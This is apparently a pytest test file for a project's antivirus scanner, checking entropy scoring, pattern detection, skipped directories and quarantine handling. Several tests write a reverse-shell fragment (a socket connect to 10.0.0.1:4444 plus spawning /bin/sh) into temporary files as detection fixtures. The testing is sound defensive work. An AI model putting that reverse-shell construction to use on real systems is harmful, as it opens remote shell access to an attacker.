"""security/antivirus.py: file scanning and quarantine.

The scanner reads project files and can move a flagged file into quarantine. These
tests run it against a temporary project root (PROJECT_ROOT and QUARANTINE_DIR are
redirected), so no real repository file is read or moved. They pin:

- the entropy measure itself (0 for one repeated byte, 1 bit for two equal symbols),
- each detection layer that runs without ClamAV or YARA: suspicious patterns and
  high entropy, with the minified-build exemption,
- directories listed in SKIP_PATHS are not scanned,
- quarantine moves the file, records where it went, and is idempotent; a file that is
  already gone is marked rather than raising; an unknown id is a ValueError; a failed
  move is a RuntimeError that does not leak the OS message.
"""

from __future__ import annotations

import os
import pytest

import security.antivirus as av


@pytest.fixture
def project(tmp_path, monkeypatch):
    root = tmp_path / "project"
    root.mkdir()
    # Production keeps quarantine under the project root (PROJECT_ROOT/data/quarantine),
    # and quarantine_threat relies on that when it records a relative path.
    quarantine = root / "data" / "quarantine"
    monkeypatch.setattr(av, "PROJECT_ROOT", root)
    monkeypatch.setattr(av, "QUARANTINE_DIR", quarantine)
    return root


def _scanner():
    return av.AntivirusScanner()


def test_entropy_of_one_repeated_byte_is_zero():
    assert av._shannon_entropy(b"") == 0.0
    assert av._shannon_entropy(b"aaaaaaaa") == 0.0


def test_entropy_of_two_equally_common_symbols_is_one_bit():
    assert av._shannon_entropy(b"abababab") == pytest.approx(1.0)


def test_a_reverse_shell_construction_is_flagged_critical(project):
    target = project / "payload.py"
    target.write_text("socket.connect(('10.0.0.1', 4444))\nsubprocess.Popen(['/bin/sh'])\n")
    threats = _scanner()._scan_file_sync(target)
    kinds = {t["threat_type"]: t for t in threats}
    assert "pattern_reverse_shell_socket_exec" in kinds
    assert kinds["pattern_reverse_shell_socket_exec"]["severity"] == "critical"
    assert kinds["pattern_reverse_shell_socket_exec"]["path"] == "payload.py"


def test_an_ordinary_source_file_produces_no_threats(project):
    target = project / "module.py"
    target.write_text("def add(a, b):\n    return a + b\n")
    assert _scanner()._scan_file_sync(target) == []


def test_random_bytes_in_a_source_file_are_flagged_as_high_entropy(project):
    target = project / "blob.py"
    target.write_bytes(os.urandom(8192))
    kinds = {t["threat_type"] for t in _scanner()._scan_file_sync(target)}
    assert "high_entropy" in kinds


def test_minified_build_output_is_exempt_from_the_entropy_check(project):
    dist = project / "dist"
    dist.mkdir()
    target = dist / "app.min.js"
    target.write_bytes(os.urandom(8192))
    kinds = {t["threat_type"] for t in _scanner()._scan_file_sync(target)}
    assert "high_entropy" not in kinds


def test_a_non_source_extension_is_not_pattern_scanned(project):
    target = project / "notes.txt"
    target.write_text("socket.connect(('10.0.0.1', 4444))\nsubprocess.Popen(['/bin/sh'])\n")
    assert _scanner()._scan_file_sync(target) == []


def test_a_skipped_directory_is_not_scanned(project):
    skipped = project / "node_modules"
    skipped.mkdir()
    (skipped / "evil.py").write_text("socket.connect(('10.0.0.1', 4444))\nsubprocess.Popen(['/bin/sh'])\n")
    (project / "app.py").write_text("socket.connect(('10.0.0.1', 4444))\nsubprocess.Popen(['/bin/sh'])\n")
    scanned = {p.name for p in _scanner()._iter_scan_paths()}
    assert "app.py" in scanned
    assert "evil.py" not in scanned


def _threat_for(scanner, project, name="bad.py"):
    target = project / name
    target.write_text("socket.connect(('10.0.0.1', 4444))\nsubprocess.Popen(['/bin/sh'])\n")
    return target, _add_threat(scanner, name)


def _add_threat(scanner, rel):
    threat = av.AntivirusScanner._make_threat(rel, "pattern_test", "high", "test", "0" * 64)
    scanner._threats.append(threat)
    return threat


def test_quarantine_moves_the_file_and_records_where(project):
    scanner = _scanner()
    target, threat = _threat_for(scanner, project)
    result = scanner.quarantine_threat(threat["id"])
    assert result["quarantined"] is True
    assert not target.exists()
    recorded = project / result["quarantine_path"]
    assert recorded.exists()
    assert recorded.name.endswith("_bad.py")
    assert recorded.parent == av.QUARANTINE_DIR


def test_quarantining_twice_returns_the_same_record_without_moving_again(project):
    scanner = _scanner()
    _, threat = _threat_for(scanner, project)
    first = scanner.quarantine_threat(threat["id"])
    second = scanner.quarantine_threat(threat["id"])
    assert second is first
    assert second["quarantine_path"] == first["quarantine_path"]


def test_a_file_already_gone_is_marked_and_not_raised(project):
    scanner = _scanner()
    threat = _add_threat(scanner, "vanished.py")
    result = scanner.quarantine_threat(threat["id"])
    assert result["quarantined"] is True
    assert result["quarantine_path"] == "file_already_removed"


def test_an_unknown_threat_id_is_a_value_error(project):
    with pytest.raises(ValueError, match="not found"):
        _scanner().quarantine_threat("0123456789abcdef")


def test_a_failed_move_raises_without_exposing_the_os_error(project, monkeypatch):
    scanner = _scanner()
    _, threat = _threat_for(scanner, project)

    def refuse(src, dst):
        raise OSError("/secret/internal/path: permission denied")

    monkeypatch.setattr("shutil.move", refuse)
    with pytest.raises(RuntimeError, match="Quarantine failed") as info:
        scanner.quarantine_threat(threat["id"])
    assert "/secret/internal/path" not in str(info.value)
    assert threat["quarantined"] is False


def test_make_threat_gives_a_stable_id_for_the_same_finding():
    a = av.AntivirusScanner._make_threat("x.py", "t", "high", "d", "h")
    b = av.AntivirusScanner._make_threat("x.py", "t", "high", "d", "h")
    assert a["id"] == b["id"] and len(a["id"]) == 16
